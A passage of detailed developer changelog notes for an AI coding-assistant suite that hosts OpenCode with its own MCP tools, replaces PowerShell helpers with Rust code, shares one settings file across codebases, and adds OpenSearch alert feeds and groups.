  (refused while running). The window groups by folder/category/my groups/tag/status on up to three levels
  (`acc-group-by`, folded headings `acc-folded` in localStorage), clears with two presses (`clearButton`, also under a
  run's error and in the settings sheet). **Depends on** was steps-folder only: `steps_dir_name` reads behave's
  `steps_dir` (behave.ini, .behaverc, setup.cfg, tox.ini `[behave]`, pyproject `[tool.behave]`), and `load_library`
  also reads step definitions from modules the steps folder imports (`import_closure`); the tab says why when no `.py`
  is linked.
- **Sub-agents over the message box** (`agents/subAgentRuns.ts` `SubAgentRunLog`, `ui/SubAgentsPanel.tsx`, messages
  `requestSubAgentRuns`/`subAgentRuns` - `subAgents` is the Settings message): `run_subagents`' `onStart`/`onEnd`, and
  each consultation's `onStep`/`onUsage` keyed by the process key `sub-<name>`, both in-process and in the Rust role
  process. Newest 30, cleared by a new chat, posted at most every 400 ms.
- **Read-only skills** (`skills/readOnlyIndex.ts`, `ui/settings/ReadOnlySkillsSection.tsx`): `skills.paths` (folders,
  already read-only) and `skills.readOnlyIndexes` (`{storeId, index}` on any search connection, max 10). An index is
  scanned (host-side, the writer's `scan`) into `<mirrorRoot>/readonly-skills/<slug>-<digest>/`, files chmod 0444,
  stale ones removed, now / every 30 min / on demand; a failed read keeps the last copy. Team-skill shape, whole skill
  files, or plain text named by path; chunks joined by line; several owners of a name: first by owner, reported;
  `always` never carried. They join `extraSkillDirs` last (anything else wins a name), are kept out of the team pool
  (`isReadOnlySkill` beside `isPersonalSkill`), and the panel editor refuses to save in them. The Folders panel shows
  only the save folder (`hideExtras`); `saveSkillDirs.paths` is optional and the handler now keeps the rest of
  `skills` - it used to replace the block and could write every loaded folder, bucket copies too, into `paths`.
- **Answered, not changed**: owners' approval (§12aq) needs a team admin list in OpenSearch; with one, a non-owner's
  change through write_skill/update tools is submitted and not written or published, and everybody - the editor too -
  keeps the approved version until the owner or an admin approves. Edits outside those tools (an editor, the panel
  editor, a bucket or repository by hand) are not checked.
- Tests: `acceptance.rs`/`gherkin.rs` unit tests, `ui/acceptance.test.ts`, `ui/agentic.test.ts`,
  `agentic/sharedSetups.test.ts`, `agents/subAgentRuns.test.ts`, `SubAgentsPanel.test.tsx`,
  `skills/readOnlyIndex.test.ts`, `ReadOnlySkillsSection.test.tsx`, and `apps/host/src/agenticWorkspace.test.ts` (Auto
  mode and handoff in an issue chat on a running host). **Not verified in a running Fire Code window or against a live
  OpenSearch.**

## 12bu. Fire Open Code (package 0.1.0, built 2026-12-09, unpublished)

Fire Code's shell hosting the user's own installed OpenCode instead of Light Code, with our tools through one MCP
server. `docs/fire-open-code.md` holds the decisions, what was measured on OpenCode 1.19.6 and the remaining phases -
read it before changing anything here. The load-bearing rules:

- **Never write the user's OpenCode setup, never bundle OpenCode.** Our config is a layer in our data folder passed
  with `OPENCODE_CONFIG` (`opencode/config.ts`); secrets become `{env:}` references whose values go only into the
  OpenCode process. **No plugins and no `OPENCODE_CONFIG_DIR`**: measured, any configured plugin costs a silent
  two-minute start.
- **Tools**: `shapeForOpenCode` (`opencode/surface.ts`) leaves out what OpenCode has and advertises only search_docs,
  call_tool, forget_docs, light_code_help, read_tool_result. The relay (`--opencode-mcp`) reaches the chat's host at
  `/api/opencode/*` with a per-start token; `openCodeCall` runs the loop's own path (`runToolCallOutsideTurn`). The
  layer sets OpenCode's permission to `allow` for those five, because OpenCode would ask once for `call_tool` and one
  "always" would cover everything behind it; **Light Code's gate decides per inner tool**, shown in the side panel.
- **One binary, two editions** (`apps/sun/native/src/edition.rs`): `fire-open-code.exe` or `FIRE_OPEN_CODE=1` has its
  own data folder, lock, AUMID and title. Each tab runs `opencode --port N` in ConPTY (`pty.rs`, `opencode_app.rs`)
  inside the host's job, drawn by xterm.js 6.0.0 vendored in `ui/vendor` (this edition only adds
  `style-src 'unsafe-inline'`). The host announces how to start OpenCode on a `light-code-opencode:` line that is
  never logged.
- Package `@chosengeneration/fire-open-code` (`apps/sun/npm-open`, `scripts/build-open.mjs`, `scripts/smoke-open.mjs`,
  own version). Verified in a running window and by the smoke test against the real OpenCode 1.19.6.
- **Phases 3-6 (2026-12-10)**, details in the doc: the side panel is a **companion** (`OpenCodeCompanion.tsx`:
  approvals, OpenCode's todos, model picker, context and handoff, MCP onboarding), not a second chat. The host follows
  the chat's OpenCode server (`opencode/link.ts`, attached when Fire Code sends the port) and delivers every message
  meant for "the agent" into OpenCode's session (`prompt_async`; observer notes with `noReply`). Model choice is
  `openCode.profileId`/`model`; a provider change rebuilds the layer and reloads (`/instance/dispose`) or restarts
  OpenCode with `-m`/`-s` - never mid-reply. **`-s` overrides `-m`**: OpenCode's TUI reopens a session on its last
  user message's model, so a chosen model is first put on the session as a silent synthetic message
  (`OpenCodeLink.chooseModel`) - reported as the picker "not using the selected model".
  **OpenCode 2 is supported beside 1.x** (Fire Open Code 0.3.0; docs/fire-open-code.md "OpenCode 2"): 2.x has no
  `--port`/`-m` and a different `/api`, so each tab starts a private `opencode serve` with `OPENCODE_PASSWORD` and the
  TUI connects with `--server`; `OpenCodeServer`'s v2 mode and `opencode/v2.ts` turn 2.x answers into 1.x shapes. The
  program is found by reading npm's launcher (error 193 was a `.cmd` started as a program) or chosen in Settings →
  OpenCode. The command is `fire-opencode` (was `fire-open-code`; the exe stem accepts both, the data folder is
  unchanged). **Fire Code's vault, mirrors and codebase folders are used when Fire
  Code is installed** (`edition::fire_code_root`), so skills, tools and approvals are one set. MCP servers found
  elsewhere on the PC are onboarded from the panel (`opencode/mcpSources.ts`). `http_request` takes the session's
  user messages as the user's words. **Other codebases and outside files** (0.3.2): with reach on, the layer allows OpenCode's `external_directory`, asks on `edit` for full paths (a file inside the project reaches `edit` by its relative path - measured on 2.5.1) and denies Fire Code's floor (`fileReachPermissions`); the per-session instructions name the other codebases and send work there through `ask_codebase_agent`. Never test an older OpenCode against the user's `~/.local/share/opencode` - give it its own XDG folders. **Pasting** (0.3.2): Ctrl+V reaches the browser, not xterm; a pasted picture is saved by the host and its path pasted (OpenCode attaches it), with a `look_at_image` note when our model cannot see pictures. **MCP parity**: split arguments, a working folder through `--mcp-run`, 60 s start-up instead of OpenCode's 5 s. Own icon, built into a second exe (`FIRE_ICON=open-code`, `target/open`). **Native OpenCode approval prompts are impossible on 1.19.6** (a v2 permission is
  answered allow, the v1 TUI lists none): a TUI toast points at the panel.
- **MCP servers run once, in Light Code** (Fire Open Code 0.3.4): the layer gives OpenCode a relay per server (`relayedOpenCodeMcp`, `--opencode-mcp --mcp-server <name>`) to Light Code's own connection (`McpRegistry.relayView`/`callRelayed`), so OpenCode's state is the MCP tab's. OpenCode starting a second copy failed servers that hold a file, port or lock, and handed them its whole environment (a proxy URL with a password: httpx InvalidURL). Codebases start only when opened in this edition; one shared Light Code panel; dark mode uses OpenCode's palette (read from its binary). Fire Code: a codebase is woken for one schedule state at most every 30 minutes (`schedule_wake_due`) - an unarmed schedule in a shared settings file woke every codebase seconds after each sleep. See docs/fire-open-code.md.
- **Skills and tools the Light Code way** (Fire Open Code 0.3.5): OpenCode's `skill` tool is off in the layer and skills are found with `firecode_search_docs`; the user's own OpenCode skill folders join the skill path read-only, only under Fire Open Code (`opencode/skillFolders.ts`), never published or changed; skill and tool folders refuse OpenCode's writes, so creation goes through `write_skill`/`create_python_tool`; Settings → Skills copies OpenCode skills in on request. Dark mode uses the colours OpenCode 2 actually draws (#080808, accent #7699fe; `.oc-v1` for 1.x). `lifecycle.log` records every agent start/stop with its caller (the wake/sleep-together report is not yet explained). OpenCode always gets loopback in NO_PROXY.
- **0.3.6**: each tab's instructions name its own codebase first (a model asked which codebase it was on answered with
  the first sibling listed); the tab's **Web** button shows OpenCode 2's own web page from the tab's private server
  (`?auth_token=` = base64 `opencode:<password>`, path from the host's `op: web`, never `opencode pair`); `firecode`
  gets the relayed servers' 120 s and its relay waits while the host is starting. Two OpenCode 2 servers starting at the
  same moment on a fresh database break on a migration - never start several tabs at once. See docs/fire-open-code.md.
- **0.3.7-0.3.8**: OpenCode's own tab row is hidden and each chat owns one conversation; the web page is the default view; one accent and mode for the window, the panel and the web page (a frame
  script, `ui/opencode-web-theme.js`, sets the page's own theme storage and accent variables; a mode change opens a new
  frame from the signed-in address - a reload loses the sign-in). See docs/fire-open-code.md.
- **0.3.9 (2026-12-12; VS Code 0.258.0, host 0.238.0, Fire Code 0.137.0)**: `new_id()` in `state.rs` needs its counter - codebases added in one loop shared
  an id and all opened the first (`separate_shared_ids` repairs lists at start). The web page fills the tab, our buttons
  lie over it; 2.x terminals start only when looked at, and one warm chat is kept ready (`spare.rs`; in Fire Code too, its page loaded hidden - the `spare` message). One OpenCode server
  shared by chats was rejected: its tools belong to the chat that started it. **Import from OpenCode** (Settings →
  Providers, `opencode/importSetup.ts`, every product) only adds, marks what a repository brought and never gives that a
  key, and never sends a key to the page. See docs/fire-open-code.md.
- **0.3.10 (2026-12-12; VS Code 0.259.0, host 0.239.0, Fire Code 0.138.0)**: `#` and `@` list specialists and other codebases in
  OpenCode's web page (a picker in the frame script fed by the chat page's own messages), Copy image / PNG / SVG over each
  drawn diagram, and **`save_picture`** in every product (`tools/savePicture.ts`, `charts/svg.ts`: a chart or diagram spec to
  a .png or .svg; the PNG is drawn by the open chat page through `rasterizeSvg`). See docs/fire-open-code.md.
- **Dark is #161616 everywhere in Fire Open Code** (0.3.12): OpenCode's page grey, in `shell.css`, `client.css` and the frame
  script. Matching the page to the window's near-black instead (0.3.11) was rejected as too black.
- **0.3.14 (2026-12-13)**: icon buttons over OpenCode (new session, handoff, Strategy in its own window - an extra viewer
  of the chat's host, `server.ts` `Connection` extras); the plan and strategy reach OpenCode as silent notes
  (`openCodePlanNote`, `isOpenCodePlanNote` keeps them out of user text); Anti Hallucinator notes shown in the panel; **a
  chat never opens another chat's conversation** (`opencode-conversations.json` claims, no "latest" fallback); the MCP
  relay is its own small bundle (`dist/relay.cjs`, `@light-code/core/relay` - keep the bridge out of it); hidden idle
  chats let go of OpenCode's page; **the shell's lookups of a chat's page skip `[data-oc-web]`** (a parked chat page made
  OpenCode's frame "the first frame", which was then replaced). Pasted pictures get thumbnails. See docs/fire-open-code.md.
- **Lighter (Fire Open Code 0.3.17, Fire Code 0.142.0, host 0.243.0; docs/fire-open-code.md "Lighter")**: OpenCode
  reaches `firecode` and MCP servers over HTTP at the chat's host (`opencodeMcpHttp.ts`, no relay programs); OpenCode is
  always given a folder with a capital drive letter (`openCodeFolder` / Rust `opencode_folder` - it opened `d:\` and
  `D:\` as two projects); **one copy of each stdio MCP server per window** through the keeper (core `mcp/broker.ts`,
  `platform/node/mcpBrokerPipe.ts`, Rust `keeper.rs`, `relay.cjs --mcp-keeper`), joined by exact spec; spare chat and
  launch starts off (`keepChatReady`, `startAtLaunch`); `--codebase-dir` and `mcpBroker` forwarded by `server.ts` (the
  first never was); `fire-opencode --cli` takes the codebase's launch from `fire-opencode.exe --cli-spec`. A request's
  `close` fires once its body is read - listen to the response's to cancel a call.
- **Fire Open Code 0.3.20 (2026-12-16)**: the font size scales OpenCode's pixel text sizes and line heights in its stylesheets, never the root size (spacing is rem, so that zoomed the page).
- **Fire Open Code 0.3.19 / Fire Code 0.143.0 / host 0.244.0 (2026-12-15)**: Fire Code's chat tabs come with its codebases
  (`merge_fire_code_chats`, once for older ones, and a menu item; conversations do not - OpenCode cannot read them);
  fonts reach OpenCode's page; no Anti Hallucinator notes on screen; the memory total is every process under Fire Code
  (`host::tree_memory`, private working set). **Stop** ends a turn within three seconds whatever runs (`untilStopped` in
  `agent/loop.ts`; MCP calls get the signal, a Python call ends its worker). **Python setup is shared** by a codebase's
  chats (`python/envCache.ts`: uv's location and the package check, keyed by site-packages times). **A JupyterHub
  codebase may be an agentic workspace with Jira alone** (`Config.hub`/`AgenticConfig.hub`): no Bitbucket, branch or
  pull request; each issue's chat works on the hub codebase and reports done with the files it changed.
- **The agentic workspace over OpenCode**: `agenticBusy` counts OpenCode's session replying; every agentic message is
  delivered with `agenticGuidance` after it (OpenCode never sees our system prompt), naming `firecode_call_tool` (the MCP server is `firecode` since 0.3.1; `light_code_help` is shown as `firecode_help`) for
  the agentic tools; the OpenCode registry is rebuilt when the chat's agentic part changes; OpenCode's tokens are counted
  per issue (`OpenCodeLink` `onUsage`); the page reports OpenCode's busy/idle to Fire Code. `opencode/agentic.test.ts`.
  **Not run against a live Jira from Fire Open Code.**
## 12bv. Fire Code's credentials in Light Code, message times, editors, and four reported faults (VS Code 0.254.0, host 0.234.0, Fire Code 0.133.0, Fire Open Code 0.3.3, fire-fs 1.7.0, JetBrains 0.4.80)

Asked for together, from real use.

- **Fire Code's saved credentials in Light Code** (`platform/node/fireCodeVault.ts`, `apps/sun/native/src/vault_read.rs`).
  The vault key is DPAPI-protected, which Node cannot reach, so the helper's `vault` op opens it and returns **only the
  `credential:<id>#<field>` values asked for** - never the key, never anything else in the vault, nothing written, no key
  ever created. Names come from `credentials.json`. `withFireCodeCredentials` answers `credential:` keys the host's own
  store lacks, under `CredentialPointerStore`, so the existing "Use a saved credential" picker (now answered by the bridge
  on `requestCredentials` in VS Code) and `light_code.credential` both work. VS Code uses the helper it carries (an
  installed Fire Code may be older); the Node host does so only when Fire Code did not start it and never with `--server`.
- **Message times**: `at` on user and assistant `ChatMessage`s (set by `Conversation`), carried to transcript text
  entries and shown under each bubble (`messageTime`: time today, "Yesterday", a date, a year). **Never sent to a
  model** - every adapter builds its request field by field; check that stays true before adding a provider.
- **Read-only skills index picker**: each index is a card; `requestReadOnlySkillIndexes` lists a saved connection's
  indexes through the writers' new optional `listCollections` (OpenSearch indexes **and aliases**, each `_cat` read on its
  own since one is often denied; Qdrant; Chroma). Typing still works when listing is refused.
- **Outlook harvest time budget** (worker.ps1): online-mode mailboxes read every property from the server, so a batch
  timed out every time for exactly the users with the most mail ("Outlook did not answer within 60s", no prompt). The
  harvest stops at `budgetMs` (tool timeout less 15 s), gives each folder a share of the time, returns
  `incomplete` folders, and `syncMail` never marks those as having no older history. `+=` on arrays replaced by a List.
- **"unexpected frame while waiting for autosys_status"** (monitoring): up to four checks share one Python worker; the
  second is served inside the first's wait, and the host may answer the first call first. `_EARLY_ANSWERS` in
  `worker/main.py` keeps such an answer until its wait resumes. `nestedCall.test.ts` reproduces the exact message on the
  old worker.
- **Which editor this is**: the system prompt said "VS Code workspace" everywhere. `HostServices.editorName`
  (`describeWhere`): VS Code by default, the plugin's `--ide "<ApplicationInfo full name>"`, "Fire Code", or "a browser".
- **Debug sessions by codebase**: `chooseDebugSession` prefers a paused session in this chat's codebase, then any in it,
  then paused anywhere; the relay request carries `folder`, the plugin's `LightCodeDebugRelay` picks that project's
  session and says which IDE and project (`ide`, `folder` on the snapshot). Evaluation goes to the same choice.
- **Open in VS Code / IntelliJ IDEA / PyCharm** (Fire Code, `editors.rs`): the folder says (`.vscode` or
  `.code-workspace`; `.idea` with a Python or Java module/SDK); otherwise VS Code and the JetBrains IDEs installed here
  (installers, Toolbox, PATH) are offered. Both menus; a chat tab opens its own folder.
- **An index at the wrong embedding width rebuilds itself** (VS Code 0.255.0, host 0.235.0, Fire Code 0.134.0; reported: "Collection stores 1536-dimensional vectors, but the configured embedding model produces 1024" on every try, even after emptying the local Qdrant folder - the running Qdrant kept it). Writers throw `CollectionWidthError` and gained `deleteCollection` (only a collection carrying Light Code's ownership mark); `ensureCollectionRebuilding` (`rag/rebuildCollection.ts`) deletes and remakes it for the tool and skill index, the codebase index (its manifest then counts as stale) and the person's own team skills collection (then every skill is sent). Mail, datasets and copies keep the error - their contents cannot all be read again here. Verified against the real bundled qdrant.exe.
- **Not verified**: a live Fire Code vault from VS Code (a DPAPI-sealed test vault only), a real online-mode mailbox, a
  live IntelliJ/PyCharm debugger, and the IDE detection against real installs beyond this machine.

## 12bw. No PowerShell: Office, Teams and negotiate in the Rust helper (VS Code 0.270.0, host 0.250.0, Fire Code 0.149.0, Fire Open Code 0.3.25, fire-fs 1.8.0)

Asked for: "make sure we no longer use powershell script tools? some times it raises securities issue, please replace
them with rust based tools". A hidden `powershell.exe -ExecutionPolicy Bypass` / `-EncodedCommand` started by an editor is
the shape endpoint security flags (the directory lookup already moved for that reason, 0.161.0).

- **`fire-fs office`** (`apps/sun/native/src/office.rs`, `office_com.rs`): a long-running mode, one JSON request per line
  on stdin, `{id, ok, result|error}` per line on stdout - the worker.ps1 protocol, so `office/bridge.ts` changed only its
  spawn (`helper office`). A function-for-function port: every `excel.*` and `outlook.*` op, the retry rules (TRANSIENT,
  DISCONNECTED reconnect once), `advice`, the ROT and window-pane fallbacks, attach-only (`start_excel` has exactly two
  callers, excel.open and excel.create), macros disabled while opening, no Send. `worker.ps1`, `workerSource.ts` and
  `generate-office-worker.mjs` are deleted; the TypeScript tests read `office.rs` instead.
- **Late-bound COM** with the `windows` 0.62 crate: `GetIDsOfNames` + `Invoke` (METHOD|PROPERTYGET as PowerShell did),
  VARIANT <-> `Var`, a COM failure keeps its HRESULT (EXCEPINFO scode for DISP_E_EXCEPTION), `_NewEnum` read off the raw
  VARIANT (it is VT_UNKNOWN, not a dispatch). A static `IOleMessageFilter` on an STA retries busy calls up to
  `PATIENCE_MS` (30 s). **SAFEARRAY 2-D indices are `[row, col]` for both put and get** - measured; the other order is
  DISP_E_BADINDEX.
- **`teamsEnter`** (`teams_keys.rs`): the Teams Enter keypress, same rules (foreground Teams window unchanged for 2.5 s,
  re-checked just before `keybd_event`); the request carries only `dry` and `waitSeconds`.
- **`negotiate`** (`negotiate.rs`): WinHTTP, auto-logon policy low and default credentials on a 401, proxy credentials on
  a 407, a named proxy bypassing loopback, else Windows' own proxy settings; a .pfx client certificate; body base64.
- **`HostServices.windowsHelper`**: the helper for these three - VS Code's bundled slim `fire-fs.exe`, the Node host's
  bundled one or Fire Code's (`bundledHelper() ?? fastFs`). `officeAvailable()` needs it; without one the Office tools,
  Teams' send and negotiate are absent or say so.
- **`noPowerShell.test.ts`** fails on any product code that starts PowerShell. Allowed: Fire Code's Settings →
  Environment running a `.ps1` the user picked (`environment.rs`), and `commands.shell` set to PowerShell by the user.
  Build scripts under `scripts/` are not product code.
- **Verified**: every Excel op except open/create against a real Excel 16 in a private hidden instance (`excel_live`,
  `LC_EXCEL_E2E=1`); negotiate and its proxy 407 against loopback servers; the Teams dry run (refuses with VS Code in
  front). **Not verified**: Outlook (not running here), macros (VBA trust off), open/create (they show Excel), a real
  Teams send, negotiate against a real Kerberos server.

## 12bx. One settings file for every codebase; alert feeds from OpenSearch; groups (VS Code 0.271.0, host 0.251.0, Fire Code 0.150.0, Fire Open Code 0.3.26)

Asked for together. (1) "you are checking uv env, mcp server and tools per chat ... provide an option in fire code to
choose one of existing configs as global config ... do this check only once when fire code starts". (2) An alert
monitoring option: an OpenSearch index another process fills with alerts (HTML, severity, then a **source**), polled
by Fire Code and shown "in a beautiful way", with groups for monitors (shareable with the team), filters (text,
severity, source), every existing snooze/acknowledge/dismiss, the agent's help, "no skill associated" said plainly, and
right-click → create a skill **with the agent**.

- **One settings file** (`Settings.global_config`, Fire Code's Settings row; `prepare.rs`). `State::config_file(key)` is
  the one answer to "which settings file does this chat use": the global file when set, else the codebase's own - every
  former read of `project.config_file` goes through it (start, spare chat, CLI, acceptance, agentic, monitoring, the
  executor). With it set, every host also gets `--shared-cache-dir <data>/shared-cache` (`HostServices.sharedCacheDir`),
  which replaces `codebaseDir` for the created venv and the MCP tool list (`mcp-tools.json`), so all codebases share
  one environment and one remembered tool list. At launch (after the startup script) Fire Code starts one host with
  `--prepare <file>` (id `~prepare`, eager session, no schedules, no keeper): the normal warm-up, then
  `McpRegistry.waitForAll(60s)` asks every server for its tools, `services.onPrepared` writes
  `{seconds, python, mcpReady, mcpFailed, skills}` and the host exits. The row shows that; **Prepare again** re-runs it.
  Choosing a file restarts idle chats (never busy ones, never `~` ids). Off by default - nothing changes then.
  **Per-codebase things are unchanged**: approvals, codebase instructions, checkpoints and history stay per codebase.
  `apps/host/src/prepare.test.ts` runs a preparing host with a real MCP server and a broken one. Note: `noToken`
  disables the eager session (identity is no longer the single local user) - a test needing one must leave it out.
  **Reported "stuck while preparing, super slow"** (VS Code 0.272.0, host 0.252.0, Fire Code 0.152.0): the preparer and
  every chat started at launch (plus idle chats restarted when the file is chosen) all saw no python.exe in the shared
  venv and each ran `uv venv`, which **replaces** an existing environment - they recreated it under one another while
  others started Python from it. `ensureVenv` (`python/uv.ts`) now creates under a `<venv>.creating` lock (`wx`; taken
  over when its pid is gone or past 150 s; waiters give up after 3 min), re-checking once it holds it
  (`venvLock.test.ts`). The preparer skips the gateway sign-in, git and the expert (nothing shared), caps the warm-up at
  2 minutes and reports `unfinished` parts. **Any new "create if missing" in a shared folder needs the same lock.**
  **Still "checking uv and tools" (VS Code 0.278.0, host 0.258.0, Fire Code 0.166.0)**, measured this time
  (`apps/host/src/chatAfterPrepare.test.ts`: a real preparer then chats on one shared folder, every step logged with
  `LIGHT_CODE_STARTUP_TRACE=1`): a chat read every skill folder 6-8 times (`postSchedules` reloaded skills on every MCP state
  and tool change); `refreshSkills` is single-flight now and `postSchedules` uses `skillsCurrent(60s)` (no read while the
  folders are watched and were read within a minute). And `envCache.ts` answers expired after a day, so after a day open
  every chat checked again: uv is now kept while its file (found on PATH for a bare `uv`) is unchanged, packages while the
  interpreter and site-packages are, 30 days at most. **Found by the faster start**: a specialist's briefing read the live
  roster, which a background check (the Claude command line) can change mid-turn - the process was replaced and its
  context lost (`strategyEndToEnd.test.ts`, Rust process). The roster and skills are fixed per turn now (`turnBriefing`,
  beside `agentBriefingTools`).
  **"Each chat still checks uv and Python tools"** (VS Code 0.281.0, host 0.261.0, Fire Code 0.169.0): the preparer works in
  its own empty folder, so it never saw the codebases. Measured with real uv/Python (`chatStartupShared.test.ts`): a
  codebase's first chat started a Python worker to adopt a machine-approved tool, every chat ran `git --version`, and the
  bar listed uv and venv steps. Now Fire Code passes `--prepare-codebase` for every non-hub codebase and branch folder
  (`LaunchSpec.prepare_codebases`), and `PythonManager.prepareCodebases` resolves each one's interpreter (as a chat
  would), adopts approvals into the folder's `.registry.json` (a temporary worker when the codebase has its own venv) and
  asks the package check. Package answers are kept **per module per environment** (`envCache.ts` `envs`; were per whole
  question, so codebases importing different sets never shared). `cachedProgram` keeps git's and the expert CLI's answers
  in the same file while their file is unchanged. The preparer writes `prepared.json` (`PREPARED_MARKER`); a chat finding
  it shows one step, "using what Fire Code prepared" (`SETUP_STEPS`), and every program a chat still starts is logged
  `[python] asked …` / `[python] started the worker` - the test asserts none. A chat never ran the package check during
  its own start (`checkPackages` returns before `ready`); it runs on later refreshes, where the per-module answers apply.
  **Still "preparing forever"** (Fire Code 0.158.0, reported again): chats started with the preparer still did its work at the
  same moment in the same folders. Chats on the shared file now **wait for the preparer** (`Preparer.hold`/`holds_chats`,
  `start()` in main.rs; at most `HOLD_CHATS_SECS` = 90 s, released by `release_held_chats` on exit, launch failure, the 4-min
  stop or the hold running out); the tab says "Waiting for Fire Code to prepare…" (`preparing` in the status). And
  `host.rs` reports a host's exit when the **process** ends - its output readers get 2 s - not when its pipes close: a
  child holding a copy of them would have hidden the exit for good.
  **Switching the setting on raced too** (Fire Code 0.159.0, raised by the user): `set_global_config` restarted idle chats
  *before* `prepare_now`, so `holds_chats()` was false and they all prepared beside the preparer. Now: `drop_spare`,
  `stop_idle_chats` (a chat still starting counts as idle and is stopped mid-warm-up), `prepare_now`, then `start` each -
  held. Chats that were working go to `Preparer.switch_later` and are restarted from `prepare_tick` once idle, off screen
  and the preparer is done (`switch_finished_chats`). Never mid-turn.
- **Alert feeds** (`packages/core/src/monitoring/alertFeed.ts`, Rust `alerts.rs` pure + `alerts_app.rs` runtime,
  window `ui/alerts.{html,css,js}`). **Read only** through `OpenSearchClient.search` on the executor host (Fire Code has
  no network, invariant 2): `monitorRequest {kind: 'alertFeed', op: poll|test}`. Every field is named by the user
  (dotted paths; blank falls back to the usual names). Cursor = epoch ms of the newest alert, asked `gte` (so the
  boundary document comes back and is deduped by `alert_key` = sha256(feed, doc id)). First poll reads `firstHours` back
  and shows without notifying. Kept per feed in `<monitoring>/alerts/<feed>.json` (3000 alerts / 90 days), the HTML
  per alert in `alerts/html/<feed>/<key>.html`. **Field mapping** (asked for while building it): "Read the index"
  (`testAlertFeed`) returns the fields with their mapping types, the newest document flattened by dotted path
  (`flattenDocument`, examples) and `suggestMapping` (names, then a date-typed field for time) - the dialog's mapping
  table chooses from them. **Message format** (`Feed.message_format` / `messageFormat`: auto, html, text): plain text is
  escaped into a pre-wrap div by `messageHtml` before storage, so the served page is always HTML; `auto` uses
  `looksLikeHtml` (known tags only - `a < b` or `<PAY_1>` are text); each alert keeps `format` and the window shows it.
  The page is served at `/alert-html` under `ALERT_POLICY` (sandbox, no
  script, `img-src data:`, no network) in a sandboxed frame. **A frame's address must be relative** (`alert-html?…`):
  WebView2 serves Fire Code's pages from `http://sun.localhost/`, and a frame given `sun://…` is refused with "This
  content is blocked. Contact the site owner" (reported: no alert message could be read in 0.150-0.151). Severity words → levels (`severity_level` + the feed's
  `severityMap`; unknown is purple). An alert is open / acknowledged (optionally until) / snoozed / older (past
  `openHours`) / dismissed; acknowledging lasts until the alert is gone (alerts do not "get worse"). Notifications use
  the monitoring modes and quiet hours (`announce_feed`), with Open / Acknowledge / Snooze 1 hour buttons. Title-bar
  count includes feeds (`feed_alert_count`).
- **Skills for alerts**: `Feed::skill_for` = the alert's own skill field, else `sourceSkills[source]`, else the feed's
  skill. The window asks the executor which exist (`skillCheck`). **Explain** with no skill answers "There is no skill
  associated with this alert" at once, without the model (asked for); with one, `explainForMonitor` reads the skill
  and uses `EXPLAIN_FEED_SYSTEM`. **Create a skill… with the agent** (right-click, or the detail pane) opens a chat with
  a prefilled message asking the agent to `write_skill` under `skill_name_for` (`alert-<source>`), asking the user with
  `ask_user_form`, and links that name to the source (`sourceSkills`) so the next alert from it is explained with it.
- **Tiles, several at once, Hide** (asked for next): the window's layout switch (`alerts-layout`) shows compact tiles
  in a grid with the alert in a drawer over it; picking is the box, Ctrl/Shift+click, Ctrl+A, or - in tiles, once one is
  picked - a plain click. `Alert.hidden` (ops `hide`/`unhide`) is its own state, first in `alert_state`: out of every
  view (All included), counting and notifying nothing, listed under the Hidden tab with Make visible.
- **The alert page follows the window's mode** (asked: "only sub tags like span with style color - will we respect
  that? … respect light or dark … beautiful"): `alert_page(html, dark, accent)` uses the window's surface, typography
  and accent, and `adapt_colours` rewrites only colours - in `style` attributes, `<style>` rules and the old
  `bgcolor`/`color` attributes - moving lightness, never hue, where it would not read (dark text or light backgrounds in
  dark mode; near-white text or near-black backgrounds in light). A declaration block whose background stays keeps its
  text colour (the author's pair). Checked by screenshots of a sample in both modes (`preview_pages`, ignored test).
  **Tables and highlights** (asked: "make sure to show cell highlights properly"): `adapt_colours` walks every tag with
  a stack of open elements (implied `td`/`tr` ends handled). On cell, row and inline elements (`marks()`), a coloured
  background (`is_highlight`: saturation ≥ 0.25, lightness 0.12-0.94) is **kept as written in both modes**, and gets a
  text colour that reads on it (`text_on`) when it has none; text inside an element whose background is kept keeps the
  author's colour (white `<font>` in a navy header row). Paper - white or grey, or `body`/`table`/`div` rules - moves
  with the mode. **`bgcolor` is a presentational hint and loses to any stylesheet rule**, so the page's own row stripes
  **Our own shading is wrapped in `:where()`** (Fire Code 0.168.0, reported: a green header row from the alert's `<style>`
  showed white text on the window's background) - its attribute selectors outranked a plain `th {}` rule. And a `<style>`
  rule is paper only by its **subject** (`selector_is_paper`: `table.a th` is a cell, not the table); thead/tbody/tfoot
  mark like rows. Checked by headless Edge screenshots of `GREEN_HEADERS` in both modes.
  and `th` shading use `:not([bgcolor]):not([style*="background" i])`; a wide table scrolls (`overflow-x` on body).
- **Fix display with the agent** (asked: "if there is any problem in displaying the alert, possible for local agent fix
  and display it properly? may be we can have a button for it"): op `repair` → executor `{kind: 'repairHtml', html,
  problem}` → `repairAlertHtml` (the monitoring model, `REPAIR_HTML_SYSTEM`, secrets redacted, `htmlFromReply`) →
  `Pending::FeedRepair` → `<key>.agent.html` beside the recorded one, served with `&v=agent`. `Alert.repaired` and
  `repair_missing` (`words_missing`: words and numbers of the recorded text absent from the repair, markup words
  ignored) - the pane labels it **Shown as repaired by the agent**, names what is missing, offers **Show as recorded**
  (window-only, `state.recorded`) and **Forget the repair** (`unrepair`). The recorded HTML is never changed; the
  repair is pruned with its alert.
- **Groups** (`alerts.rs` `Group`: id, name, colour, members `m:<monitor>` / `f:<feed>`, shared, by, at). Local groups
  live in `alert-feeds.json`; a **shared** group is a `kind: group` document `group:<id>` in the team history index
  (`MonitorHistoryStore.saveGroup/groups/removeGroup`, replaced on save, last save wins and records who), read every 5
  minutes; `prune` never deletes `kind: group`. Sharing needs `team_ready()`. Dashboard: arrange **Team and personal /
  By group / Alerts by source** (`dash.arrange`, localStorage), right-click any tile → Group. **By group is folders**
  (asked for: "treated like folders, when double click on group, it should show underlying alerts ... grouped status
  indicator on group folder"): `folderTile` (colour strip, worst level's glow, a bar and chips by level, open alerts),
  plus a "Not in a group" folder (`LOOSE_GROUP`); `dash.openGroup` shows one with **‹ Groups**, Esc or Backspace back.
  **One click opens it** (Fire Code 0.162.0, asked for; it was a remembered double-click). **Groups nest**
  (`Group.parent`; asked for: "folder inside a folder, more levels if needed"): `alerts::group_parent` (Rust) and
  `groupParentOf` (shell.js) agree - a parent that is missing or would loop counts as the top level, so a colleague's
  shared group inside a group only they keep shows at the top. `group_parent_problem` refuses a save into itself or a
